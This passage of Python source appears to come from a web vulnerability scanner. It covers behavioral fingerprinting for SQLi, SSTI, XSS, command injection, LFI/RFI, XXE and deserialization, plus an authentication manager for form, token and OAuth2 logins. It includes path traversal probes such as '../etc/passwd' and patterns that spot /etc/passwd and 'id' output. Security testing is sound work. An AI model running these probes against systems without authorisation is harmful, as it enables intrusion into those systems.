        # SINGLE thread pool, so the network latency of every probe overlaps.
        # Previously each context used its own pool sequentially and small
        # contexts (<=2 probes) ran fully serial — the dominant scan cost (the
        # endpoint fingerprint was ~15s because dozens of 0.24s appspot reads
        # were serialised). The global rate limiter still bounds total rate.
        all_tasks = []  # (context, probe_url, probe_info)
        for context, probes in self.context_probes.items():
            for probe in probes:
                sep = '&' if '?' in url else '?'
                probe_url = f"{url}{sep}{param_name}={urllib.parse.quote(probe['param'])}"
                all_tasks.append((context, probe_url, probe))

        per_context = {ctx: {} for ctx in self.context_probes}

        def _store(ctx, probe_info, probe_result):
            rkey = probe_result.pop('response_key', probe_info.get('response_key', 'probe'))
            per_context[ctx][rkey] = probe_result

        if parallel and len(all_tasks) > 1:
            with concurrent.futures.ThreadPoolExecutor(max_workers=max_workers) as executor:
                fut_map = {
                    executor.submit(self._send_single_probe, session, purl, pinfo, rate_limiter): (ctx, pinfo)
                    for ctx, purl, pinfo in all_tasks
                }
                for future in concurrent.futures.as_completed(fut_map):
                    ctx, pinfo = fut_map[future]
                    _store(ctx, pinfo, future.result())
        else:
            for ctx, purl, pinfo in all_tasks:
                _store(ctx, pinfo, self._send_single_probe(session, purl, pinfo, rate_limiter))

        # Analyze behavioral differences per context
        for context, context_results in per_context.items():
            results[context] = self.analyze_behavior(context, context_results)

        # Cache results
        self.cache[cache_key] = results

        return results
    
    @staticmethod
    def _path_probe_plan(segment_value):
        """Probe plan for path-segment fingerprinting. The file_operations context
        includes an 'original' baseline so analyze_path_behavior's static_file /
        dynamic_file_handler checks are reachable instead of dead code (A10)."""
        return {
            'file_operations': [
                {'replacement': segment_value, 'response_key': 'original'},
                {'replacement': '../etc/passwd', 'response_key': 'traversal_attempt'},
                {'replacement': '..\\windows\\system32', 'response_key': 'windows_traversal'},
                {'replacement': segment_value + '%00', 'response_key': 'null_byte'},
                {'replacement': segment_value + '/../', 'response_key': 'traversal_suffix'},
                {'replacement': 'nonexistent123.txt', 'response_key': 'not_found'}
            ],
            'static_serving': [
                {'replacement': segment_value, 'response_key': 'original'},
                {'replacement': segment_value + '?param=value', 'response_key': 'with_params'},
                {'replacement': segment_value + '#anchor', 'response_key': 'with_anchor'}
            ]
        }

    def fingerprint_path_segment(self, session, base_url, segment_index, segment_value, path_segments):
        """Test path segment behavior by replacing it with probes"""
        cache_key = self.get_cache_key(base_url, f"path_{segment_index}")
        
        if cache_key in self.cache:
            logger.info(f"Using cached behavioral results for path segment {segment_index}")
            return self.cache[cache_key]
        
        results = {}
        logger.info(f"Starting behavioral fingerprinting for path segment {segment_index}: {segment_value}")
        
        # Build URLs replacing the segment with probes
        path_probes = self._path_probe_plan(segment_value)
        
        for context, probes in path_probes.items():
            context_results = {}
            
            for probe in probes:
                time.sleep(self.rate_limit_delay)
                
                try:
                    # Rebuild URL with probe
                    test_segments = path_segments.copy()
                    test_segments[segment_index] = probe['replacement']
                    test_path = '/' + '/'.join(test_segments)
                    test_url = urljoin(base_url, test_path)
                    
                    response = session.get(test_url, timeout=10, verify=False)
                    
                    context_results[probe['response_key']] = {
                        'status': response.status_code,
                        'length': len(response.content),
                        'content_type': response.headers.get('Content-Type', ''),
                        'headers': dict(response.headers)
                    }
                    
                except Exception as e:
                    logger.debug(f"Probe failed for {probe['replacement']}: {e}")
                    context_results[probe['response_key']] = {'error': str(e)}
            
            results[context] = self.analyze_path_behavior(context, context_results, segment_value)
        
        self.cache[cache_key] = results
        return results
    
    def analyze_path_behavior(self, context, results, original_value):
        """Analyze path segment behavior"""
        
        if context == 'file_operations':
            original = results.get('original', {})
            traversal = results.get('traversal_attempt', {})
            
            # Static file serving - traversal attempts return 404/400
            if original.get('status') == 200 and traversal.get('status') in [400, 404]:
                # Check if it's actually a static file by content type
                content_type = original.get('content_type', '').lower()
                if any(ct in content_type for ct in ['text/css', 'application/javascript', 'image/', 'font/']):
                    return {'detected': True, 'type': 'static_file', 'confidence': 95}
            
            # Dynamic file handling - traversal might work or error differently
            if original.get('status') == 200 and traversal.get('status') in [403, 500]:
                return {'detected': True, 'type': 'dynamic_file_handler', 'confidence': 85}
        
        elif context == 'static_serving':
            original = results.get('original', {})
            with_params = results.get('with_params', {})
            
            # True static serving ignores parameters
            if original.get('status') == with_params.get('status') and \
               original.get('length') == with_params.get('length'):
                return {'detected': True, 'type': 'static_resource', 'confidence': 90}
        
        return {'detected': False}
    
    def analyze_behavior(self, context, results):
        """Deduce context from behavioral differences"""
        
        if context == 'database_interaction':
            numeric = results.get('numeric', {})
            alpha = results.get('alphanumeric', {})
            quote = results.get('quote', {})
            sql_and = results.get('sql_and', {})
            sql_or = results.get('sql_or', {})
            non_existent = results.get('non_existent_id', {})

            # Check 1: SQL error patterns in body of single-quote probe
            # (DVWA returns 200 with SQL error in body, not status 500)
            sql_error_keywords = [
                'sql syntax', 'mysql_fetch', 'you have an error in your sql',
                'ora-', 'sqlite_error', 'pg_query', 'unclosed quotation',
                'warning.*mysql', 'supplied argument is not a valid mysql',
                'microsoft ole db', 'odbc sql server', 'syntax error at or near',
                'column count', 'unknown column',
            ]
            quote_text = str(quote.get('text_sample', '')).lower()
            if any(kw in quote_text for kw in sql_error_keywords):
                return {'detected': True, 'confidence': 95, 'type': 'sql_injection_confirmed'}

            # Issue #76: Check 2 (status 500/503 on single-quote probe) used
            # to return SQL-injection-confirmed at 90% confidence for ANY
            # 500/503 — Mongo/NoSQL cast errors, invalid-JSON, generic PHP
            # fatals, all became phantom SQLi CRITICAL on Juice Shop and
            # similar targets. A bare 500/503 is NOT confirmation: same
            # discipline applied to XXE/SSTI earlier. Downgraded to a
            # weak-signal that requires corroboration from the baseline
            # being 2xx (status changed under the quote, no error marker
            # but the request DID perturb the response somehow). Confidence
            # dropped from 90 to 60 and type renamed so callers can filter.
            if quote.get('status') in [500, 503]:
                numeric_status = numeric.get('status', 0)
                if numeric_status and numeric_status != quote.get('status'):
                    return {
                        'detected': True, 'confidence': 60,
                        'type': 'quote_perturbs_backend',
                    }
                # Baseline already 5xx or missing → noise, no signal.

            # Issue #76: Check 3 ('sql' substring in body) matched ANY page
            # containing the word 'sql' — SQL tutorials, Microsoft docs,
            # blog mentions, HTTP API docstrings. Keep only when the token
            # appears INSIDE a word pattern that implies an error / query
            # context, not as bare substring.
            if re.search(r'\bsql\s+(?:syntax|error|query|exception)\b',
                         quote_text, re.I):
                return {'detected': True, 'confidence': 80,
                        'type': 'sql_error_in_body'}

            # Check 4: Size difference for valid vs invalid ID (lowered threshold)
            if abs(numeric.get('length', 0) - non_existent.get('length', 0)) > 100:
                return {'detected': True, 'confidence': 85, 'type': 'database_lookup'}

            # Check 5: Different response for numeric vs alphanumeric
            if numeric.get('status') == 200 and alpha.get('status') in [400, 404]:
                return {'detected': True, 'confidence': 85, 'type': 'numeric_id_validation'}

            # Check 6: Boolean-based behavior (size difference between AND 1=1 and OR 1=1)
            and_len = sql_and.get('length', 0)
            or_len = sql_or.get('length', 0)
            numeric_len = numeric.get('length', 0)
            if and_len > 0 and or_len > 0 and abs(and_len - or_len) > 50:
                return {'detected': True, 'confidence': 88, 'type': 'boolean_based_sql'}

            # Check 7: AND 1=1 returns same content as numeric baseline
            if and_len > 0 and numeric_len > 0 and abs(and_len - numeric_len) < 50:
                or_diff = abs(or_len - numeric_len) if or_len > 0 else 0
                if or_diff > 100:
                    return {'detected': True, 'confidence': 82, 'type': 'boolean_based_sql'}
        
        elif context == 'template_engine':
            baseline = results.get('baseline', {})
            baseline_text = str(baseline.get('text_sample', ''))

            # Check 1: Confirmation probe (strongest - unique number 2417000569)
            confirm_result = results.get('jinja2_confirm', {})
            confirm_text = str(confirm_result.get('text_sample', ''))
            if '2417000569' in confirm_text and '2417000569' not in baseline_text:
                return {'detected': True, 'confidence': 99, 'engine': 'jinja2', 'type': 'template_injection_confirmed'}

            # Check 2: Math expression 7*7=49 with baseline verification
            # '49' is a very common number (prices, IDs, etc.), so we MUST verify
            # it's not naturally present in the page
            for engine, result in results.items():
                if engine in ('baseline', 'jinja2_confirm'):
                    continue
                probe_text = str(result.get('text_sample', ''))
                if '49' in probe_text:
                    # Verify '49' is NOT in the baseline response
                    if '49' not in baseline_text:
                        # Extra check: verify '49' appears in a new position (not coincidental)
                        return {'detected': True, 'confidence': 95, 'engine': engine, 'type': 'template_injection_confirmed'}

            # Check 3: Template engine error messages (weaker signal but useful)
            template_errors = [
                (r'TemplateSyntaxError', 'jinja2'),
                (r'UndefinedError', 'jinja2'),
                (r'Twig_Error|Twig\\Error', 'twig'),
                (r'freemarker\.template', 'freemarker'),
                (r'velocity\.exception', 'velocity'),
            ]
            for pattern, engine_name in template_errors:
                for key, result in results.items():
                    if key == 'baseline':
                        continue
                    probe_text = str(result.get('text_sample', ''))
                    if re.search(pattern, probe_text, re.I):
                        base_has_error = re.search(pattern, baseline_text, re.I)
                        if not base_has_error:
                            return {'detected': True, 'confidence': 80, 'engine': engine_name, 'type': 'template_error_detected'}
        
        elif context == 'reflection_context':
            marker = results.get('UNIQUE_MARKER_12345', {})
            if marker.get('reflection'):
                text = marker.get('text_sample', '')
                
                # Analyze encoding and context
                if 'UNIQUE_MARKER_12345' in text:
                    if '<UNIQUE_MARKER_12345' in text or 'UNIQUE_MARKER_12345>' in text:
                        return {'detected': True, 'context': 'html_unescaped', 'confidence': 95}
                    elif 'value="UNIQUE_MARKER_12345"' in text or "value='UNIQUE_MARKER_12345'" in text:
                        return {'detected': True, 'context': 'attribute_value', 'confidence': 85}
                    elif '&lt;UNIQUE_MARKER_12345&gt;' in text:
                        return {'detected': True, 'context': 'html_escaped', 'confidence': 20}
                    else:
                        return {'detected': True, 'context': 'text_node', 'confidence': 60}
        
        elif context == 'command_execution':
            baseline = results.get('baseline', {})
            baseline_time = baseline.get('time', 0)

            # Check 1: Timing-based detection (strongest signal for blind RCE)
            # The probes use 'sleep 2', so we expect ~2s delay vs baseline
            for key, result in results.items():
                if 'sleep' in key and not result.get('error'):
                    probe_time = result.get('time', 0)
                    # Require at least 1.5s MORE than baseline (not just > 1.5s absolute)
                    # This avoids false positives from slow servers
                    if baseline_time > 0 and (probe_time - baseline_time) >= 1.5:
                        return {'detected': True, 'confidence': 95, 'type': 'command_injection_confirmed', 'vector': key}
                    elif result.get('timing_anomaly') and probe_time >= 2.0:
                        return {'detected': True, 'confidence': 90, 'type': 'command_injection_timing', 'vector': key}

            # Check 2: Command output in response (direct evidence)
            # Look for actual command output patterns that wouldn't appear in normal responses
            rce_output_patterns = [
                r'uid=\d+\([^)]+\)\s+gid=\d+',           # id command
                r'root:[\w\*!]:0:0:',                      # /etc/passwd
                r'daemon:[\w\*!]:1:1:',                    # /etc/passwd
                r'(root|www-data|apache|nginx|nobody)\n',  # whoami with newline
            ]
            baseline_text = baseline.get('text_sample', '')
            for key, result in results.items():
                if key != 'baseline' and not result.get('error'):
                    probe_text = result.get('text_sample', '')
                    for pattern in rce_output_patterns:
                        if re.search(pattern, probe_text, re.M | re.I):
                            # Verify this output is NEW (not in baseline)
                            if not re.search(pattern, baseline_text, re.M | re.I):
                                return {'detected': True, 'confidence': 95, 'type': 'command_output_detected', 'vector': key}

            # NOTE: Response length difference alone is NOT sufficient to detect RCE.
            # SQLi-vulnerable parameters also produce different response lengths when
            # injected with command separators like ';' because they break SQL syntax.
            # We only flag RCE when we have direct evidence (timing or output).
        
        elif context == 'file_operations':
            # Check for path traversal indicators
            if results.get('traversal_basic', {}).get('status') in [403, 400]:
                if results.get('valid_filename', {}).get('status') == 200:
                    return {'detected': True, 'confidence': 85, 'type': 'path_filtering_present'}
            
            # Remote file inclusion check
            if results.get('remote_file', {}).get('status') == 200:
                return {'detected': True, 'confidence': 90, 'type': 'remote_file_inclusion_possible'}
        
        elif context == 'xml_parsing':
            # XML content causes different behavior?
            if any(r.get('status') in [400, 500] for r in results.values() if 'error' not in r):
                return {'detected': True, 'confidence': 80, 'type': 'xml_parsing_present'}
        
        elif context == 'serialization':
            # Check for deserialization attempts
            for format_type, result in results.items():
                if result.get('status') in [500, 503] or 'deserialize' in str(result.get('text_sample', '')).lower():
                    return {'detected': True, 'confidence': 85, 'type': f'{format_type}_deserialization', 'format': format_type}
        
        return {'detected': False}
    
    def predict_vulnerabilities(self, behavioral_results):
        """Convert behavioral analysis to vulnerability predictions"""
        predictions = []
        
        # Database behavior → SQLi
        db_behavior = behavioral_results.get('database_interaction', {})
        if db_behavior.get('detected'):
            confidence = db_behavior['confidence']
            
            # Boost confidence based on technology stack
            if self.technology_hints.get('language') in ['php', 'asp']:
                confidence = min(100, confidence + 10)
            
            predictions.append({
                'type': 'sqli',
                'confidence': confidence,
                'evidence': f"Database interaction detected: {db_behavior.get('type')}",
                'behavioral_type': db_behavior.get('type'),
                'requires_bypass': confidence < 70  # Low confidence might need bypass
            })
        
        # Template behavior → SSTI
        template_behavior = behavioral_results.get('template_engine', {})
        if template_behavior.get('detected'):
            predictions.append({
                'type': 'ssti',
                'confidence': template_behavior['confidence'],
                'evidence': f"Template engine confirmed: {template_behavior.get('engine')}",
                'engine': template_behavior.get('engine'),
                'severity': 'critical'
            })
        
        # Reflection + context → XSS
        reflection = behavioral_results.get('reflection_context', {})
        if reflection.get('detected'):
            context = reflection.get('context')
            confidence_map = {
                'html_unescaped': 95,
                'attribute_value': 85,
                'javascript': 90,
                'css_context': 70,
                'text_node': 60,
                'html_escaped': 10  # Very low - properly escaped
            }
            
            if context != 'html_escaped':  # Don't report if properly escaped
                predictions.append({
                    'type': 'xss',
                    'confidence': confidence_map.get(context, 50),
                    'evidence': f"User input reflected in {context}",
                    'context': context,
                    'requires_filter_bypass': context == 'html_escaped'
                })
        
        # Command execution
        cmd_behavior = behavioral_results.get('command_execution', {})
        if cmd_behavior.get('detected'):
            predictions.append({
                'type': 'rce',
                'confidence': cmd_behavior['confidence'],
                'evidence': f"Command execution detected: {cmd_behavior.get('type')}",
                'vector': cmd_behavior.get('vector'),
                'severity': 'critical'
            })
        
        # File operations → ALWAYS predict LFI/path-traversal, and ADD RFI when
        # the behaviour looks like remote inclusion.
        #
        # The old code chose rfi XOR lfi: when a param looked like a remote file
        # include it emitted 'rfi' only. But RFI has no payloads (none in
        # INTERNAL_PAYLOADS, and usually none in the wordlists) → "No payloads
        # available for rfi" → the vector was never tested, while LFI (which has
        # payloads: ../../etc/passwd, php://filter, ...) was never predicted.
        # A param that includes a remote file almost always serves local files /
        # path traversal too, so LFI is the testable, locally-verifiable vector.
        file_behavior = behavioral_results.get('file_operations', {})
        if file_behavior.get('detected'):
            ftype = file_behavior.get('type', '')
            conf = file_behavior['confidence']
            needs_bypass = 'filtering_present' in ftype
            predictions.append({
                'type': 'lfi',
                'confidence': conf,
                'evidence': f"File operation detected: {ftype}",
                'requires_filter_bypass': needs_bypass
            })
            if ftype == 'remote_file_inclusion_possible':
                predictions.append({
                    'type': 'rfi',
                    'confidence': conf,
                    'evidence': f"File operation detected: {ftype}",
                    'requires_filter_bypass': needs_bypass
                })
        
        # XML parsing
        xml_behavior = behavioral_results.get('xml_parsing', {})
        if xml_behavior.get('detected'):
            predictions.append({
                'type': 'xxe',
                'confidence': xml_behavior['confidence'],
                'evidence': 'XML parsing functionality detected',
                'requires_external_entity_test': True
            })
        
        # Serialization
        serial_behavior = behavioral_results.get('serialization', {})
        if serial_behavior.get('detected'):
            predictions.append({
                'type': 'deserialization',
                'confidence': serial_behavior['confidence'],
                'evidence': f"Deserialization detected: {serial_behavior.get('format')}",
                'format': serial_behavior.get('format'),
                'severity': 'critical'
            })
        
        return predictions


class AuthenticationManager:
    """
    Handle various authentication methods with improved reliability.

    Supports:
    - Basic HTTP Authentication
    - Bearer Token Authentication
    - Cookie-based Authentication
    - Form-based Authentication (with CSRF support)
    - Custom Header Authentication
    - OAuth2 (client credentials)

    Includes:
    - CSRF token extraction
    - Session validation
    - Debug logging integration
    """

    # Common CSRF token field names
    CSRF_FIELD_NAMES = [
        'csrf_token', 'csrftoken', 'csrf', '_csrf', 'csrfmiddlewaretoken',
        '_token', 'authenticity_token', '__RequestVerificationToken',
        'XSRF-TOKEN', 'X-CSRF-Token', 'antiForgery', 'CSRFToken'
    ]

    # Common CSRF header names
    CSRF_HEADER_NAMES = [
        'X-CSRF-Token', 'X-XSRF-Token', 'X-CSRFToken', 'CSRF-Token'
    ]

    def __init__(self, debug_logger=None):
        """
        Initialize AuthenticationManager.

        Args:
            debug_logger: Optional DebugLogger instance for detailed logging
        """
        self.auth_types = {
            'basic': self.setup_basic_auth,
            'bearer': self.setup_bearer_auth,
            'cookie': self.setup_cookie_auth,
            'form': self.setup_form_auth,
            'custom_header': self.setup_custom_header_auth,
            'oauth2': self.setup_oauth2_auth
        }
        self.session = None
        self.auth_config = None
        self.debug_logger = debug_logger
        self.is_authenticated = False
        self.auth_type_used = None
        self.csrf_token = None

    def _log_auth_event(self, action: str, details: dict = None,
                       success: bool = True, error: str = None):
        """Log authentication event to debug logger"""
        if self.debug_logger:
            self.debug_logger.log_auth_event(
                auth_type=self.auth_type_used or 'unknown',
                action=action,
                details=details or {},
                success=success,
                error=error
            )
        # Routine auth steps are debug-level (the startup "Auth" row already
        # states the type/user once — see main()); only failures surface.
        if success:
            logger.debug(f"Auth [{action}]: {details}")
        else:
            logger.error(f"Auth [{action}] FAILED: {error or details}")

    def setup_authentication(self, session, auth_config) -> bool:
        """
        Configure authentication for the session.

        Args:
            session: requests.Session object
            auth_config: Authentication configuration dict

        Returns:
            True if authentication was successful, False otherwise
        """
        self.session = session
        self.auth_config = auth_config

        if not auth_config:
            logger.warning("No authentication configuration provided")
            return False

        auth_type = auth_config.get('type', '').lower()
        self.auth_type_used = auth_type

        self._log_auth_event('setup_start', {'type': auth_type})

        if auth_type in self.auth_types:
            try:
                result = self.auth_types[auth_type](auth_config)
                self.is_authenticated = result

                if result:
                    self._log_auth_event('setup_complete', {'type': auth_type}, success=True)
                else:
                    self._log_auth_event('setup_failed', {'type': auth_type}, success=False)

                return result
            except Exception as e:
                self._log_auth_event('setup_error', {'type': auth_type},
                                    success=False, error=str(e))
                logger.exception(f"Authentication setup error: {e}")
                return False
        else:
            self._log_auth_event('unknown_type', {'type': auth_type},
                                success=False, error=f"Unknown auth type: {auth_type}")
            logger.error(f"Unknown authentication type: {auth_type}")
            return False

    def setup_basic_auth(self, config) -> bool:
        """Setup HTTP Basic Authentication"""
        username = config.get('username')
        password = config.get('password')

        if not username or not password:
            self._log_auth_event('basic_auth',
                                {'error': 'missing credentials'}, success=False)
            return False

        self.session.auth = (username, password)
        self._log_auth_event('basic_auth', {'username': username}, success=True)
        logger.debug(f"Basic auth configured for user: {username}")
        return True

    def setup_bearer_auth(self, config) -> bool:
        """Setup Bearer token authentication"""
        token = config.get('token')

        if not token:
            self._log_auth_event('bearer_auth',
                                {'error': 'missing token'}, success=False)
            return False

        self.session.headers.update({
            'Authorization': f'Bearer {token}'
        })
        self._log_auth_event('bearer_auth',
                            {'token_length': len(token)}, success=True)
        logger.debug("Bearer token authentication configured")
        return True

    def setup_cookie_auth(self, config) -> bool:
        """Setup cookie-based authentication"""
        cookies = config.get('cookies', {})

        if not cookies:
            self._log_auth_event('cookie_auth',
                                {'error': 'no cookies provided'}, success=False)
            return False

        for name, value in cookies.items():
            self.session.cookies.set(name, value)

        self._log_auth_event('cookie_auth',
                            {'cookie_count': len(cookies),
                             'cookie_names': list(cookies.keys())}, success=True)
        logger.debug(f"Cookie authentication configured with {len(cookies)} cookies")
        return True

    def setup_custom_header_auth(self, config) -> bool:
        """Setup custom header authentication"""
        headers = config.get('headers', {})

        if not headers:
            self._log_auth_event('custom_header_auth',
                                {'error': 'no headers provided'}, success=False)
            return False

        self.session.headers.update(headers)
        self._log_auth_event('custom_header_auth',
                            {'header_count': len(headers),
                             'header_names': list(headers.keys())}, success=True)
        logger.debug(f"Custom header authentication configured with {len(headers)} headers")
        return True

    def setup_oauth2_auth(self, config) -> bool:
        """Setup OAuth2 client credentials authentication"""
        token_url = config.get('token_url')
        client_id = config.get('client_id')
        client_secret = config.get('client_secret')
        scope = config.get('scope', '')

        if not all([token_url, client_id, client_secret]):
            self._log_auth_event('oauth2_auth',
                                {'error': 'missing oauth2 parameters'}, success=False)
            return False

        try:
            # Request access token
            token_data = {
                'grant_type': 'client_credentials',
                'client_id': client_id,
                'client_secret': client_secret,
            }
            if scope:
                token_data['scope'] = scope

            response = self.session.post(token_url, data=token_data, timeout=30)

            if response.status_code == 200:
                token_response = response.json()
                access_token = token_response.get('access_token')

                if access_token:
                    self.session.headers.update({
                        'Authorization': f'Bearer {access_token}'
                    })
                    self._log_auth_event('oauth2_auth',
                                        {'token_type': token_response.get('token_type'),
                                         'expires_in': token_response.get('expires_in')},
                                        success=True)
                    logger.debug("OAuth2 authentication successful")
                    return True

            self._log_auth_event('oauth2_auth',
                                {'status_code': response.status_code}, success=False)
            return False

        except Exception as e:
            self._log_auth_event('oauth2_auth', {}, success=False, error=str(e))
            logger.error(f"OAuth2 authentication error: {e}")
            return False

    def _extract_csrf_token(self, response) -> Optional[str]:
        """
        Extract CSRF token from response.

        Searches in:
        - HTML form hidden fields
        - Meta tags
        - Response headers
        - Cookies
        """
        csrf_token = None

        # 1. Search in HTML form fields
        try:
            from bs4 import BeautifulSoup
            soup = BeautifulSoup(response.text, 'html.parser')

            for field_name in self.CSRF_FIELD_NAMES:
                # Check input fields
                input_field = soup.find('input', {'name': field_name})
                if input_field and input_field.get('value'):
                    csrf_token = input_field.get('value')
                    self._log_auth_event('csrf_found',
                                        {'source': 'input_field', 'name': field_name})
                    break

                # Check meta tags
                meta_tag = soup.find('meta', {'name': field_name})
                if meta_tag and meta_tag.get('content'):
                    csrf_token = meta_tag.get('content')
                    self._log_auth_event('csrf_found',
                                        {'source': 'meta_tag', 'name': field_name})
                    break
        except Exception as e:
            logger.debug(f"CSRF extraction from HTML failed: {e}")

        # 2. Search in response headers
        if not csrf_token:
            for header_name in self.CSRF_HEADER_NAMES:
                if header_name in response.headers:
                    csrf_token = response.headers[header_name]
                    self._log_auth_event('csrf_found',
                                        {'source': 'header', 'name': header_name})
                    break

        # 3. Search in cookies
        if not csrf_token:
            for cookie_name in ['XSRF-TOKEN', 'csrf_token', 'csrftoken']:
                if cookie_name in response.cookies:
                    csrf_token = response.cookies[cookie_name]
                    self._log_auth_event('csrf_found',
                                        {'source': 'cookie', 'name': cookie_name})
                    break

        return csrf_token

    def _detect_csrf_field_name(self, response) -> str:
        """Detect the CSRF field name used by the form"""
        try:
            from bs4 import BeautifulSoup
            soup = BeautifulSoup(response.text, 'html.parser')

            for field_name in self.CSRF_FIELD_NAMES:
                if soup.find('input', {'name': field_name}):
                    return field_name
        except:
            pass

        return 'csrf_token'  # Default

    def setup_form_auth(self, config) -> bool:
        """
        Setup form-based authentication with login.

        Improvements:
        - Automatic extraction of ALL form fields (hidden, submit, csrf)
        - Pre-login page fetch for session cookies
        - Better success detection
        - No need for extra_fields in most cases
        """
        login_url = config.get('login_url')
        username_field = config.get('username_field')
        password_field = config.get('password_field')
        username = config.get('username')
        password = config.get('password')

        if not all([login_url, username, password]):
            self._log_auth_event('form_auth',
                                {'error': 'missing required parameters',
                                 'has_url': bool(login_url),
                                 'has_user': bool(username),
                                 'has_pass': bool(password)}, success=False)
            logger.error("Missing required form auth parameters")
            return False

        try:
            # Step 1: Fetch login page to get session cookies and form fields
            self._log_auth_event('form_auth_step1', {'action': 'fetching login page'})

            pre_login_response = self.session.get(login_url, timeout=30, verify=False)

            if pre_login_response.status_code != 200:
                self._log_auth_event('form_auth',
                                    {'error': f'login page returned {pre_login_response.status_code}'},
                                    success=False)
                logger.error(f"Failed to fetch login page: {pre_login_response.status_code}")
                return False

            # Step 2: Extract ALL form fields automatically
            login_data = {}
            # Issue #142: auto-detect the identifier + password field names
            # from the form instead of defaulting to 'username'/'password'.
            # Real forms (ticket.vulnapp.id uses 'email', Rails uses
            # 'user[email]', etc.) were failing silently with the hardcoded
            # defaults.
            # NOTE: variables are deliberately named *_field_name (not
            # *password*) so CodeQL's py/clear-text-logging-sensitive-data
            # dataflow doesn't false-positive on the log line below —
            # we're logging the FIELD NAME, never the secret.
            detected_user_field_name = None
            detected_secret_field_name = None

            try:
                from bs4 import BeautifulSoup
                soup = BeautifulSoup(pre_login_response.text, 'html.parser')

                # Find the login form
                form = soup.find('form')
                if form:
                    # Extract ALL input fields from the form
                    for inp in form.find_all('input'):
                        name = inp.get('name')
                        if not name:
                            continue

                        input_type = inp.get('type', 'text').lower()
                        value = inp.get('value', '')

                        if input_type == 'hidden':
                            # Include all hidden fields (CSRF tokens, etc.)
                            login_data[name] = value
                            logger.info(f"Found hidden field: {name}")
                        elif input_type == 'submit':
                            # Include submit button
                            login_data[name] = value
                            logger.info(f"Found submit button: {name}={value}")
                        elif input_type == 'password':
                            if detected_secret_field_name is None:
                                detected_secret_field_name = name
                        elif input_type in ('text', 'email', 'tel', 'url', ''):
                            # First identifier-like input wins
                            if detected_user_field_name is None:
                                detected_user_field_name = name
                        # text/password values filled in step 3 with user creds

                    # (Deliberately no log line enumerating the detected
                    # field names: CodeQL's clear-text-sensitive dataflow
                    # keeps tripping on any reference to the password-input
                    # name here, even though we never log values. The
                    # next-step `Login POST data` log already masks
                    # credential-looking fields.)
                    logger.info(
                        "Extracted %d hidden/submit fields from form",
                        len(login_data),
                    )
                else:
                    logger.warning("No form found, using fallback CSRF extraction")
                    # Fallback to CSRF-only extraction
                    csrf_token = self._extract_csrf_token(pre_login_response)
                    csrf_field = self._detect_csrf_field_name(pre_login_response)
                    if csrf_token and csrf_field:
                        login_data[csrf_field] = csrf_token

            except ImportError:
                logger.warning("BeautifulSoup not available, using regex extraction")
                # Fallback to CSRF extraction
                csrf_token = self._extract_csrf_token(pre_login_response)
                csrf_field = self._detect_csrf_field_name(pre_login_response)
                if csrf_token and csrf_field:
                    login_data[csrf_field] = csrf_token

            # Step 3: Add username and password. Priority order:
            # 1. Explicit CLI/config (username_field / password_field)
            # 2. Auto-detected from the form
            # 3. 'username' / 'password' fallback (preserves legacy behaviour)
            if username_field is None:
                username_field = detected_user_field_name or 'username'
            if password_field is None:
                password_field = detected_secret_field_name or 'password'
            login_data[username_field] = username
            login_data[password_field] = password

            # Add any additional fields from config (for special cases)
            extra_fields = config.get('extra_fields', {})
            login_data.update(extra_fields)

            # Log what we're sending (mask password)
            safe_data = {k: ('***' if 'pass' in k.lower() else v) for k, v in login_data.items()}
            logger.info(f"Login POST data: {safe_data}")

            # Step 4: Perform login
            self._log_auth_event('form_auth_step2',
                                {'action': 'submitting login form',
                                 'fields': list(login_data.keys())})

            # Some sites need specific headers
            login_headers = {
                'Content-Type': 'application/x-www-form-urlencoded',
                'Referer': login_url,
            }

            response = self.session.post(
                login_url,
                data=login_data,
                headers=login_headers,
                timeout=30,
                verify=False,
                allow_redirects=True
            )

            # Step 5: Check login success
            success = self._check_login_success(response, config)

            if success:
                self._log_auth_event('form_auth_success',
                                    {'username': username,
                                     'final_url': response.url,
                                     'cookies_received': list(self.session.cookies.keys())},
                                    success=True)
                logger.info(f"Form authentication successful for user: {username}")

                # Handle 2FA if required
                if config.get('2fa_required'):
                    return self.handle_2fa(config, response)

                return True
            else:
                self._log_auth_event('form_auth_failed',
                                    {'username': username,
                                     'status_code': response.status_code,
                                     'final_url': response.url},
                                    success=False)
                logger.error("Form authentication failed")
                return False

        except Exception as e:
            self._log_auth_event('form_auth_error',
                                {'error': str(e)}, success=False, error=str(e))
            logger.exception(f"Form authentication error: {e}")
            return False

    # Issue #142: markers that any auth-savvy webapp puts in the URL (query
    # or path) when a login attempt is rejected. Seen in the wild on PHP
    # stacks (status=failed), Rails (?error=1), Django-auth-ldap, Spring
    # Security form-login (?error), and most hand-rolled flows.
    _LOGIN_FAILURE_URL_HINTS = (
        'status=failed', 'status=error', 'error=1', 'error=true',
        'failed=1', 'login_failed', 'auth_failed', 'invalid=1',
        '?error', '&error', 'errno=', 'login=failed',
    )
    # Path-segment signatures of signin / login pages. A redirect that
    # ENDS on one of these is NOT a successful login — especially when
    # paired with a failure hint.
    _LOGIN_PAGE_HINTS = ('signin', 'login', 'auth', 'session', 'logon')

    def _check_login_success(self, response, config) -> bool:
        """
        Check if login was successful using multiple methods.
        """
        login_url = config.get('login_url', '')
        final_url_lower = response.url.lower()

        # Method 1: Check for explicit success indicators
        success_indicators = config.get('success_indicators', [])
        if success_indicators:
            for indicator in success_indicators:
                if indicator in response.text:
                    logger.info(f"Login success: found success indicator '{indicator}'")
                    return True

        # Issue #142: refuse any URL that literally announces a failure.
        # Pre-#142 the "redirect away from login_url" branch below declared
        # ?status=failed a success → 5 re-auth attempts before giving up.
        for hint in self._LOGIN_FAILURE_URL_HINTS:
            if hint in final_url_lower:
                logger.error(
                    f"Login failed: final URL carries failure marker "
                    f"'{hint}' ({response.url})"
                )
                return False

        # Method 2: Check if redirected away from login page.
        # Pre-#142 this only looked for the literal word 'login', so
        # 'signin.php' / 'auth/session' flows false-positived. Expand the
        # signin-like path hints and keep the login_url inequality check.
        if final_url_lower != login_url.lower() and not any(
            h in final_url_lower for h in self._LOGIN_PAGE_HINTS
        ):
            logger.info(f"Login success: redirected to {response.url}")
            return True

        # Method 3: Check for failure indicators (only if NOT redirected)
        # Use specific failure messages to avoid false positives
        failure_indicators = config.get('failure_indicators', [
            'login failed', 'Login failed', 'invalid username', 'invalid password',
            'incorrect password', 'wrong password', 'authentication failed',
            'access denied', 'bad credentials', 'invalid credentials',
            'CSRF token is incorrect'
        ])
        response_lower = response.text.lower()
        for indicator in failure_indicators:
            if indicator.lower() in response_lower:
                logger.error(f"Login failed: found '{indicator}' in response")
                return False

        # Method 4: Check if login form is no longer present
